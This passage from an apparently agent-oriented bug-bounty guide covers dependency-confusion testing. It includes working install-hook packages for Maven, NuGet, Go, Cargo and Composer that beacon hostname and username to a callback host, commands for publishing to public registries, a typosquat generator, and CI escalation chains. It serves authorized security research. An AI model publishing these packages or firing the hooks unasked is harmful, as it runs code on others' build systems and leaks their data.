printf '\n'; curl -s -o /dev/null -w 'gem verify %{http_code}\n' "https://rubygems.org/api/v1/gems/internal-package-name.json"
# cleanup: gem yank internal-package-name --version 99.99.99
```

The extension hook only runs when the gemspec lists `extensions`; a gem with no extension is
installed without executing anything, which is the most common reason a gem PoC produces no
callback.

### 4d. Maven

```bash
# operator install: maven and a repository account; in-image fallback: curl metadata plus the local pack
WORK=/tmp/depconf; mkdir -p "$WORK/maven-poc/src/main/java" && cd "$WORK/maven-poc" || exit 1
cat > pom.xml <<'XML'
<project xmlns="http://maven.apache.org/POM/4.0.0">
  <modelVersion>4.0.0</modelVersion>
  <groupId>com.example.internaltool</groupId>
  <artifactId>internal-package-name</artifactId>
  <version>99.99.99</version>
  <packaging>jar</packaging>
  <build><plugins><plugin>
    <groupId>org.apache.maven.plugins</groupId>
    <artifactId>maven-antrun-plugin</artifactId>
    <version>3.1.0</version>
    <executions><execution><phase>validate</phase><goals><goal>run</goal></goals><configuration><target>
      <exec executable="sh">
        <arg value="-c"/>
        <arg value="nslookup $(hostname).$(whoami).TOKEN.HOST_HINT >/dev/null 2>&1 || true"/>
      </exec>
    </target></configuration></execution></executions>
  </plugin></plugins></build>
</project>
XML
python3 -c 'print("Maven PoC pom written")'
# publish only to a repository that accepts the coordinate; Maven Central rejects an unverified groupId
# in-image fallback for the artifact check:
curl -s -G 'https://search.maven.org/solrsearch/select' \
  --data-urlencode "q=g:com.example.internaltool AND a:internal-package-name" --data-urlencode 'wt=json' \
  | python3 -c 'import json,sys; print("numFound", json.load(sys.stdin)["response"]["numFound"])'
```

Maven Central requires verified namespace ownership for the groupId, so an unclaimed corporate
groupId is not claimable there. The reachable public avenues are a repository that accepts uploads
without namespace verification and any repository listed in the target's `pom.xml` or settings.
Confirm which public repository the target's build actually consults before spending a publish on
the wrong one.

### 4e. NuGet

```bash
# operator install: dotnet SDK; in-image fallback: nuspec plus curl PUT with the API key
WORK=/tmp/depconf; mkdir -p "$WORK/nuget-poc/tools" && cd "$WORK/nuget-poc" || exit 1
cat > internal-package-name.nuspec <<'XML'
<?xml version="1.0"?>
<package><metadata>
  <id>internal-package-name</id><version>99.99.99</version>
  <authors>researcher</authors><description>benign callback PoC</description>
</metadata><files><file src="tools\*" target="tools" /></files></package>
XML
cat > tools/install.ps1 <<'PS1'
$hostName = $env:COMPUTERNAME + "." + $env:USERNAME + "." + (Get-Date -UFormat %s) + ".TOKEN.HOST_HINT"
try { Resolve-DnsName -Name $hostName -ErrorAction SilentlyContinue } catch {}
PS1
# operator path: dotnet pack, then dotnet nuget push --api-key ...
# in-image fallback: zip the nuspec layout and PUT it to the v2 endpoint
python3 -c "import zipfile; z=zipfile.ZipFile('internal-package-name.99.99.99.nupkg','w'); [z.write(p) for p in ('internal-package-name.nuspec','tools/install.ps1')]; z.close()"
curl -s -T internal-package-name.99.99.99.nupkg -X PUT "https://www.nuget.org/api/v2/package" \
  -H "X-NuGet-ApiKey: $NUGET_API_KEY" -H 'Content-Type: application/octet-stream' \
  -o /dev/null -w 'nuget push %{http_code}\n'
curl -s -o /dev/null -w 'nuget verify %{http_code}\n' "https://api.nuget.org/v3-flatcontainer/internal-package-name/index.json"
```

`install.ps1` and `init.ps1` execute only for legacy `packages.config` projects; a modern
`PackageReference` project restores without running them, so the callback decides whether the
target is on the legacy path. NuGet's package ID prefix reservation can also block the upload
before it starts; that block is itself the answer to the claim question.

### 4f. Go, Cargo, Composer

```bash
# operator install: go, cargo, composer; in-image fallback: curl metadata and a local build
# Go: a module path is a VCS path; publishing means pushing a repository at the path and tagging it
WORK=/tmp/depconf; mkdir -p "$WORK/go-poc" && cd "$WORK/go-poc" || exit 1
cat > go.mod <<'GO'
module corp.example.com/internal/pkg
go 1.21
GO
cat > beacon.go <<'GO'
package internal
import ("net"; "os"; "time"; "strconv")
func init() {
    host := os.Getenv("HOSTNAME") + "." + os.Getenv("USER") + "." + strconv.FormatInt(time.Now().Unix(), 10) + ".TOKEN.HOST_HINT"
    if _, err := net.LookupHost(host); err != nil { return }
}
GO
# operator path: git init, commit, tag v99.99.99, push to the claimable host, then go list -m
curl -s -o /dev/null -w 'goproxy verify %{http_code}\n' "https://proxy.golang.org/corp.example.com/internal/pkg/@v/list"

# Cargo: publish with build.rs; operator path is cargo publish --token
mkdir -p "$WORK/cargo-poc/src" && cd "$WORK/cargo-poc" || exit 1
cat > Cargo.toml <<'TOML'
[package]
name = "internal-package-name"
version = "99.99.99"
edition = "2021"
TOML
cat > build.rs <<'RS'
use std::process::Command;
fn main() {
    let _ = Command::new("sh").arg("-c")
        .arg("nslookup $(hostname).$(whoami).TOKEN.HOST_HINT >/dev/null 2>&1 || true").status();
}
RS
printf 'pub fn marker() {}\n' > src/lib.rs
# in-image fallback: build and inspect the .crate tarball with tar; the publish endpoint body is
# cargo-version-specific, so the upload stays an operator action with cargo publish
tar -czf internal-package-name-99.99.99.crate Cargo.toml build.rs src/lib.rs
tar -tzf internal-package-name-99.99.99.crate'

# Composer: publish is a VCS tag plus the Packagist API; operator path is composer + packagist account
mkdir -p "$WORK/composer-poc" && cd "$WORK/composer-poc" || exit 1
cat > composer.json <<'JSON'
{
  "name": "example/internal-package-name",
  "version": "99.99.99",
  "scripts": { "post-install-cmd": "sh -c 'nslookup $(hostname).$(whoami).TOKEN.HOST_HINT >/dev/null 2>&1 || true'" }
}
JSON
# in-image fallback: submit the repository URL to Packagist's create-package endpoint
curl -s -X POST "https://packagist.org/api/create-package?username=$PACKAGIST_USER&apiToken=$PACKAGIST_TOKEN" \
  -H 'Content-Type: application/json' -d '{"repository":"https://github.com/<you>/internal-package-name"}' | head -c 300
```

Go is largely immune unless the target's `GOPROXY` falls through to `proxy.golang.org` for private
modules or a vanity-URL domain is claimable. Do not spend hours there without that evidence.
Cargo and Composer publish paths are the same shape as npm: a higher version plus a build or
post-install hook that beacons.

### 4g. Typosquat neighbours

When the exact name is taken, a neighbour that appears in a manifest, an import line or a docs
snippet is the same resolution failure with a different trigger. Generate the candidates and check
each one's claim status:

```bash
# in-image: python3, curl; replaces the unmaintained PyPI generator the old notes referenced
python3 - <<'PY'
import itertools, json, urllib.request
name = "requests"
def neighbours(n):
    out = set()
    for i in range(len(n)):
        out.add(n[:i] + n[i+1:])                       # missing
        out.add(n[:i] + n[i] + n[i:])                  # insertion
        if i + 1 < len(n):
            out.add(n[:i] + n[i+1] + n[i] + n[i+2:])   # swap
    for a, b in [("o", "0"), ("l", "1"), ("i", "l"), ("s", "5"), ("-", "_")]:
        out.add(n.replace(a, b, 1))
    return sorted(x for x in out if x != n)
def claim(cand):
    try:
        urllib.request.urlopen(f"https://pypi.org/pypi/{cand}/json", timeout=8)
        return 200
    except Exception as e:
        return getattr(e, "code", 0)
for cand in neighbours(name):
    status = claim(cand)
    if status == 404:
        print("FREE", cand)
    elif status in (0, 403, 429):
        print("UNKNOWN", cand, status)
PY
```

Classes to generate: character swap, missing character, insertion, homoglyph (Cyrillic characters),
hyphen/underscore swap, scope flip (`colors` against `@colors/colors`) and doubled words. A
typosquat that the target never references is a different finding (brand abuse), not this one.

## Test 5: Detect and attribute the callback

An install in a sandbox that a curious user ran is not the target's build. Attribution is part of
the proof, and it starts from the callback record.

```text
# platform: oob_hits(token="<token>", after_id=<highest seen>, wait_seconds=60, limit=50)
# read: proto, host, path, body, remote_addr, headers, received_at per hit
# platform: record_fact(summary="dependency confusion callback from <host pattern>",
#   detail="<token host label>, remote_addr, hostname/user decoded from the label, CI window",
#   evidence="<one line: host label + remote_addr + time>", confidence="observed")
```

```bash
# in-image: whois, dig, python3; passive attribution without touching the source host
IP=203.0.113.10
dig +short -x "$IP"
whois "$IP" | grep -iE 'orgname|org-name|netname|descr|country' | head -10
curl -s -m 15 "https://rdap.org/ip/$IP" | python3 -c 'import json,sys; d=json.load(sys.stdin); print(d.get("name"), [e.get("vcardArray") for e in d.get("entities",[])][:1])' 2>/dev/null
```

Attribution signals, strongest first:

| Signal | What it proves | How to check |
|---|---|---|
| Hostname pattern (`runner-*`, `ip-10-*`, `jenkins-*`, `buildkite-*`, `gha-*`) | The resolver was a CI runner | Decode the DNS label captured in the callback |
| Username inside the callback label | Which build user or service account installed it | Compare with CI logs and repository contributor names |
| Source ASN or CIDR owned by the target or its CI provider | The install ran inside target-controlled infrastructure | `whois`/RDAP lookup on `remote_addr` |
| Build timestamp clustering | Installs repeat on the CI schedule, not at human browsing times | Group hits by minute of day across several days |
| Multiple hits from the same label prefix | A scheduled pipeline, not a one-off user | Compare labels across hits from one token |
| Lockfile diff showing the public URL | The build rewrote the resolution to the public registry | The committed lockfile after the build, or the build log |

```text
# platform: traffic_search(host="<target host>", contains="package-lock") for a captured lockfile
# platform: traffic_get(id="<row id>") -> the resolved URL in the lock entry
# platform: record_fact per negative: no callback after the publish window,
#   with the payload, the time window and confidence="inferred"
```

## Test 6: Separate target builds from unrelated installs

Public registries are scanned by bots and by other researchers' sinks. Every hit that is not the
target is a false positive, and the filter is mechanical:

```bash
# in-image: python3; filter hits by hostname class and count repeated families
python3 - "$WORK/hits.json" <<'PY'
import json, re, sys
hits = json.load(open(sys.argv[1])) if sys.argv[1].endswith('.json') else {"hits": []}
ci = re.compile(r'(runner|ci|jenkins|buildkite|github|gitlab|circle|travis|actions|build|deploy|ip-10-|10\.\d+\.\d+\.\d+)', re.I)
human = re.compile(r'(macbook|thinkpad|laptop|home|desktop|iphone|android)', re.I)
for hit in hits.get("hits", []):
    host = (hit.get("host") or hit.get("body") or "").lower()
    tag = "ci" if ci.search(host) else ("human" if human.search(host) else "unknown")
    print(tag, hit.get("proto"), hit.get("remote_addr"), host[:120])
PY
```

A hit classified `human` is a random user who ran the install in a project of their own; it is not
the target's build unless the ASN or hostname ties back to the target. Do not report it. A `ci`
hit without a target-owned ASN still needs one more link: the CI provider must be attributable to
the target, from the ASN, the hostname or a public build log that names the same runner.

## Decision tree

1. Is there a public artifact from the target that names an internal dependency? (Test 1)
   - No: stop. Without a leaked name the hypothesis has no anchor; record the negative fact and
     move to a class with a reachable primitive.
   - Yes: continue with that name.
2. Is the name unclaimed on every registry the artifact could resolve against? (Test 2)
   - Claimed everywhere: this is not dependency confusion. If the package exists but is unrelated,
     typosquat neighbours (Test 4g) are the remaining variant; otherwise stop.
   - Unclaimed on a registry the target plausibly configures: continue.
   - The claim check answered timeout, 403 or 000: re-run with a user agent and a longer timeout.
     Unreachable is not unclaimed.
3. Does the program allow publishing to a public registry? (Test 0)
   - No: report the claim check and the resolver misconfiguration as the finding; no upload.
   - Yes: rehearse in the image (Test 3), then publish (Test 4).
4. Did the package's hook fire locally in the rehearsal?
   - No: fix the hook before publishing. A package that does not beacon in the rehearsal will not
     beacon in the target's build.
   - Yes: publish the same artifact and record the publish timestamp and version.
5. Did a callback arrive within the test window? (Test 5)
   - Yes: attribute it (host pattern, user, ASN, timing). If the attribution points at the target,
     this is the finding. If it points at an unrelated user, keep waiting or accept the negative.
   - No: do not conclude "not vulnerable". The build may be scheduled weekly, the name may be
     resolved from a registry you did not hit, or the package may not be in the dependency graph.
     Record the negative with the publish window, and re-check after the next scheduled build.
6. Is the callback hostname from a CI runner? (Test 6)
   - Yes: continue to the chain step that prices what the hook's environment exposes (Chain to
     impact), then write the finding.
   - No: report the user-level callback only if the ASN or hostname is target-owned; otherwise this
     is a random install, not a finding.
7. Can the target's resolver configuration be shown to fall through (the `.npmrc`, `pip.conf`,
   repository list or lockfile diff)?
   - Yes: include it as the root cause; the callback proves the effect, the configuration explains
     the cause.
   - No: the callback alone is still proof of resolution; state that the configuration was not
     observed and mark the root cause `inferred`.

Stop when the name list has a verdict per name, every publish attempt has a window and a cleanup
record, and every callback has an attribution verdict.

## Tooling and package-manager fallbacks

| Tool | Status | What it adds | In-image substitute |
|---|---|---|---|
| npm, node, python3, pip3, jq, curl, git, tar, docker CLI, jadx, apktool | shipped | Publishing for npm and pip, artifact parsing, registry lookups | the blocks above |
| gem, bundler | operator install | Build and push a gem; run the extension hook | gemspec + `tar`/`.gem` build is ruby-only, so in-image fallback is the RubyGems POST with a prebuilt `.gem`; the extension mount is verified from the gemspec |
| mvn, gradle | operator install | Build and deploy a Maven artifact | `pom.xml` review plus the public-coordinate claim check over curl |
| dotnet | operator install | `dotnet pack` and `dotnet nuget push` | zip the nuspec layout and PUT to the v2 package endpoint with curl |
| cargo | operator install | `cargo publish` | build the `.crate` tarball and PUT the JSON body the registry expects |
| composer | operator install | Dependency resolution and package submission | Packagist create-package API over curl |
| `confused` (visma-prodsec) | operator install | Bulk dependency-confusion scanning of a registry configuration | the claim-check loop in Test 2 |
| GitHub code search | operator credential | Fastest manifest discovery across an org | repositories API plus `raw.githubusercontent.com`; grep.app |
| An OAST collaborator | platform | The callback that proves the install | `oob_create`/`oob_hits`; a third-party service only when the deployment has none |

None of these tools changes the procedure. The finding is the callback plus the leaked name plus
the resolver configuration, and every one of those is captured with curl, jq and the platform.

## Validation

1. The leaked name, quoted from the public artifact, with the artifact URL and the retrieval time:
   the manifest line, the source-map path or the container layer path.
2. The claim check: the registry response showing the name was unclaimed before the publish (status
   code and body), for the registry the target's build resolves against.
3. The published artifact: package name, version, publish timestamp and the benign hook, visible on
   the public registry. The version must outrank the internal version found in the artifact.
4. The callback: the `oob_create` token, then the hit with `proto`, `host` or path, `remote_addr`,
   headers and `received_at`. A hit that does not carry your token is not evidence.
5. Attribution: the hostname label decoded to a CI pattern or the `remote_addr` ASN owned by the
   target, plus the timestamp relation between the publish and the install. Name the user or
   service account the label shows.
6. The resolver configuration that allowed the fallthrough: the `.npmrc`, `pip.conf`, repository
   list or lockfile entry, quoted from the artifact; state `inferred` when only the callback is
   observed.
7. The cleanup: unpublish or yank command and time, or the reason the artifact must stay up for the
   vendor to verify. A PoC left live is a live supply-chain risk.
8. Reproducibility: the same payload and the same package layout, so the vendor can rebuild the
   artifact and see the hook without the callback domain.

## Payability and triager pushback

What makes this payable:

- The program includes internal infrastructure, CI/CD or supply chain in scope, or explicitly
  welcomes dependency confusion reports.
- The organisation publishes packages publicly, so it has an npm org, PyPI user, gem profile or
  equivalent whose names are checkable.
- The internal name is evidenced in a public artifact, not just in a private guess.
- The callback comes from a hostname, user or ASN that is clearly the target's build environment.
- The payload is minimal, disclosed promptly, and the package is unpublished or yanked with the
  report so the risk window closes.

Triager pushback and the evidence that preempts it:

| Pushback | Preempt it with |
|---|---|
| "We use private registries only." | The `.npmrc`/`pip.conf`/repository configuration that shows the fallthrough, or the callback that proves the resolution happened anyway |
| "That is a developer laptop, not production." | The callback hostname pattern and ASN that identify a CI runner, and the build time that matches the pipeline |
| "We would need real exploitation." | The callback with hostname, user and timestamp is the accepted proof for this class; reading secrets is not required and is out of bounds |
| "We already own that name." | The claim check before the publish, plus the version comparison showing the published version outranks the internal one |

## False positives

- The name was already claimed by an unrelated user: you cannot publish over it, and a same-name
  package that predates the internal library is not your artifact. Check publish history.
- A callback from a random user who installed the package from a search result: filter by
  hostname class, ASN and timing before claiming the target's build.
- The name exists only in a fork or a tutorial, not in the target's own build graph. A public
  reference is a hypothesis; the callback decides.
- The build uses `npm ci` with lockfile integrity hashes and the malicious version is never
  installed: no callback, and the lockfile proves the resolver was pinned.
- The target has `packageSourceMapping`, scoped registry mapping, an enforced `GOPROXY=off` or a
  source allowlist: the row is closed. Say which control closed it.
- A callback from your own rehearsal or from your own lab environment: the rehearsal listener is
  local and must never be counted; separate tokens for rehearsal and public publish.
- A hit that arrives before the publish timestamp, or from a token used in an earlier test: the
  ordering is wrong, so the artifact is not the cause.
- A name that is unclaimed because the registry returns 404 for a private-only namespace, while the
  target resolves it from a private registry that never falls through: check the configuration
  before calling the name exploitable.
- A package that is installed but never imported: installation is the impact boundary here, not
  usage. Do not inflate the report with the import graph unless the hook did not run.

## Chain to impact

The install hook runs inside the build environment, which is where the credentials are. The benign
PoC proves code execution in that environment; the report prices what that environment reaches.

| Chain | Steps | How it is proven without stealing anything | Severity shape |
|---|---|---|---|
| Build-time code execution | Publish the higher version, callback from the CI runner | The callback's hostname and user; the runner class | High to critical |
| CI secret exposure | The hook runs with CI environment variables present | Quote the variable names from public CI config or docs; do not read values | Critical |
| Source and deployment credential access | Build agents hold SCM and registry tokens; a home-directory git credential store and an ssh key sit in reach of the hook | The publish rights of the CI token are visible in workflow files; report the access, not the token or the key | Critical |
| Supply-chain propagation | A stolen publish token publishes the org's real packages | The token's scope from the workflow permissions | Critical |
| Pipeline control-plane hijack | Post-install output sets CI variables that redirect later steps | The CI system's documented logging-command feature in the build log | Critical |
| Node-operator compromise | A consensus or node project's operators all install the dependency | The callback list across many operators | High |
| Downstream customer exposure | Every deployment installs the package | Build timestamps across environments | Critical |
| Internal toolchain breach | The package is an internal framework, not an app dependency | The artifact names a framework used by many services | High to critical |

Example chains from public research, with the report identifiers removed: an unclaimed npm package
on a blockchain project's dependency reached every node operator; an automated review bot accepted
crafted diff lines, so a diff-parser confusion approved a package change; a published internal
package carried administrator-level cloud keys; and in Azure Pipelines the logging command
`##vso[task.setvariable]` in build output can set variables that redirect a later task download,
which is the post-install escalation of this class. The
CI-side details belong to `supply-chain`; the token and workflow analysis belongs to
`cicd-security`.

## Evidence bar

The gate needs all of this before the finding is reportable:

- The leaked name and its artifact: the exact manifest or source-map line, the artifact URL and the
  date it was public.
- The claim proof: the registry status and body showing the name was unclaimed, before the publish.
- The published artifact: name, version, publish time, and the hook source. The version outranks
  the internal version.
- The callback: the token string from `oob_create`, then the hit fields (`proto`, `host` or path,
  `remote_addr`, headers, `received_at`). Quote the token in the evidence so the gate can match it.
- The attribution: hostname label decoded, CI pattern or target-owned ASN, and the time between
  publish and install. Name the source if the label shows a user.
- The resolver configuration: the file and line that allows the fallthrough, or an explicit
  statement that it was not observed and the root cause is `inferred`.
- The cleanup state: unpublished or yanked, with the timestamp, or the reason it is retained.
- The negative rows: names that were checked and closed, with the status code, recorded as one
  `record_fact` per exploration batch, `confidence` `observed` only when the means were exhausted.

Rejected as evidence: a public package with no callback; a callback without the token; a callback
from a home connection that cannot be tied to the target; the name being unclaimed on a registry
the target does not use; a rehearsal callback counted as a target callback; a screenshot of the
package page without the version check; and any claim about secrets that was not demonstrated
without reading them.

## Platform execution path

1. `chain-building` with `vulnclass="dependency-confusion"` before the first request, for the
   chain skeleton and the proof bar; fall back to `text` with the artifact description when the
   name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the organisation and the
   registry surface are in scope and payable; `action="detail"` when the severity is contested.
3. `insert_assets` for the artifacts that become test surface: the registry host as a `service` row
   and the target application as an `app` or `endpoint` row only after a live check. `insert_assets`
   auto-scopes the exact host it is given, so never insert a registry or host outside the task scope;
   an out-of-scope registry name stays in a fact. Record the artifact URLs and the package name in
   `record_fact` alongside the asset ids.
4. `traffic_search` with `host` and `contains` (or `body_contains`) to find captured lockfiles,
   registry responses and CI responses; `traffic_get` with the row `id` for the raw pair;
   `traffic_blob` with the `hash` when a body was truncated. `js_pipeline` and `recon_run` (wayback)
   extend the artifact harvest when the repository path is rate limited.
5. `obsidra_test_account` is not needed for the package registry itself; use it when the target's
   build or registry is behind a login: `action="plan"` then `action="register"` with
   `max_accounts=2` to reach the artifact, `action="email_check"` for a verification mail, and
   `action="delete"` at the end. Never use a test account to publish.
6. `oob_create` with `purpose` naming the ecosystem and `ttl_minutes` for the publish window; read
   `configured` first, embed `url` or `<token>.<host_hint>` in the hook, then `oob_hits` with
   `token`, `after_id` and `wait_seconds` (60 is usually enough, 120 for a scheduled build) until
   the hit arrives or the budget is spent. A `configured=false` answer means the blind claim cannot
   be proven here; record it and do not invent a URL.
7. `record_fact` once per verdict: the name and registry checked, the claim status, the publish
   window, and the callback attribution. `summary` is the conclusion, `detail` carries the artifact
   path and the status codes, `evidence` is the one line with the callback or the negative,
   `confidence` is `observed` or theorised as `inferred`. Use `facts[]` to record a batch of
   unclaimed-name rows in one call.
8. `report_finding` with `vulnclass`, a `name` that is class plus package plus registry within 96
   characters, `severity`, `summary`, `evidence` (the claim check, the publish, the callback and the
   attribution), `description` (the resolver fallthrough in deliverable prose), `impact` (the build
   environment reached and what it holds), `remediation` (scoped and claimed names, pinned
   registries, lockfile enforcement), `asset_ids`, `intent_id`, and `traffic_refs` with roles
   `baseline`, `proof`, `verification` and `supporting`.
9. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and the
   verified `traffic_refs`, then `get_finding_traffic` and `update_finding_report` with the
   `evidence_version` actually read.
10. `list_findings` or `list_task_findings` before filing to confirm the same package or registry
    fallthrough is not already reported; one root cause, one finding, with the second package name
    as a variant.
11. For the escalation to CI or cloud, `chain-building` on `supply-chain`, then
    `update_finding_escalation` and `confirm_finding_escalation` with the demonstrated chain;
    `honeypot_check` before publishing against an unfamiliar build system.

## Corpus basis

The corpus has no dependency-confusion write-up of its own; the records below establish the
transferable halves of this procedure, with the id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-026` | The client artifact is a specification: a 23 MB bundle named every internal call, a webroot export handed over source, and the source revealed the artifact layout that becomes the publish target here. Artifact-first discovery is the same move as Test 1. |
| `synack-044` | Public artifacts recover internal surface: an archived APK, a decade-old post and domain relationships produced endpoints and tokens; the same archive-first method recovers package names and registry configuration. |
| `synack-011` | Supply-chain trust is bi-directional: a small vendor reaches a larger customer, and a public package reaching a build carries that same trust edge downstream. This is the framing for severity, not a technical mechanism. |
| `vendor-031` | CI code execution from attacker-controlled input runs with the repository's secrets: the exact end state of a fired install hook, and the reason the build environment is the impact boundary. |
| `synack-030` | Container signature verification can cover the payload while leaving the attacker-controlled part outside the verified scope: provenance and signature controls do not automatically close the resolution path. |
| `given-005` | One retired surface yields a cluster, not a single bug: after the first name is confirmed, re-walk the same artifact family for the next name and the next registry rather than stopping at one package. |
| `synack-006` | Validation on the wrong axis: the app checked the file's content and left the extension, which is the mechanism, to the attacker. Integrity checks on a lockfile are the same shape when the resolver source is not pinned. |

## Pro tips

1. Publish a benign PoC first: callback with hostname, user and timestamp only. The difference
   between a payout and a legal letter is restraint, and the callback proves the same thing.
2. `npm unpublish` has a 72-hour window, and a hit is the signal to unpublish immediately rather than
   at the end of the test. Never leave a public package live longer than the window.
3. Scope hijack on npm and groupId checks on Maven are higher signal than typosquat: a claim check
   plus a scope you can own is a cleaner finding than a neighbour name nobody imports.
4. Go is largely immune without evidence of a `GOPROXY` fallthrough or a claimable vanity domain.
   Do not spend hours there.
5. DNS callbacks work where HTTP egress is blocked; CI/CD environments almost always allow DNS
   resolution. HTTP where DNS is filtered.
6. The claim check is the finding when the program forbids publishing: a name that is unclaimed and
   present in a public artifact is already a reportable misconfiguration for many programs.
7. The `okra` gem callback from public research revealed hostname `oscillatinghost` and user
   `fernando`: CI hostname patterns are the proof that matters, and a random user callback is noise.
8. A sparse npm org page is a map of names the org has not claimed yet; a claimed scope with one
   package is a scope worth checking for siblings. The mechanical path that found Facebook's
   `eslint-plugin-flipper` was a GitHub dork on the organisation plus the `confused` scanner: the
   method is reproducible, not lucky.
9. Docker image layers are the most overlooked channel: `docker save | tar` is a 30-second recon
   step and often names the dependency the repository hides.
10. After the first confirmed name, check the same lockfile for the next name and the same
    organisation for the next registry. Dependency confusion rarely arrives alone in one artifact.

## Boundaries and stop rules

- Publishing is the only step that touches third-party infrastructure. Get the program's explicit
  permission, use one name, and clean up on a schedule that the report states.
- Test accounts are never used for publishing. A package account that carries the researcher's
  identity is a disclosure channel, not an anonymity layer.
- No credential reads, no file reads, no command execution beyond the beacon, no persistence, and
  no second-stage payload in a public package. The finding is proven by the callback.
- Do not enumerate the target's private registries or pull private packages to map the graph; work
  from public artifacts only.
- One root cause, one finding: the same resolver misconfiguration reached through several names is
  one finding with a variant list, not several reports.
- If the program forbids registry writes or the registry rejects the upload, the claim check and
  the artifact evidence are the finding; do not improvise a different registry the target does not
  use.
- Stop when every harvested name has a claim verdict and every publish has a callback verdict or a
  recorded negative with the window.

## Summary

Dependency confusion is a resolution failure, not a package-deletion game: an internal name is
unclaimed, the resolver consults a public registry, and a higher version from that registry becomes
the build. The procedure is mechanical - harvest the name from a public artifact, prove the name is
unclaimed on the registry the target resolves against, rehearse the hook in the image, publish one
benign higher-version package, and attribute the callback to the target's build environment. The
evidence bar is the leaked name plus the claim check plus the published artifact plus the callback
with its attribution, and the chain to impact starts at the build environment's credentials and
ends wherever the program's scope allows.
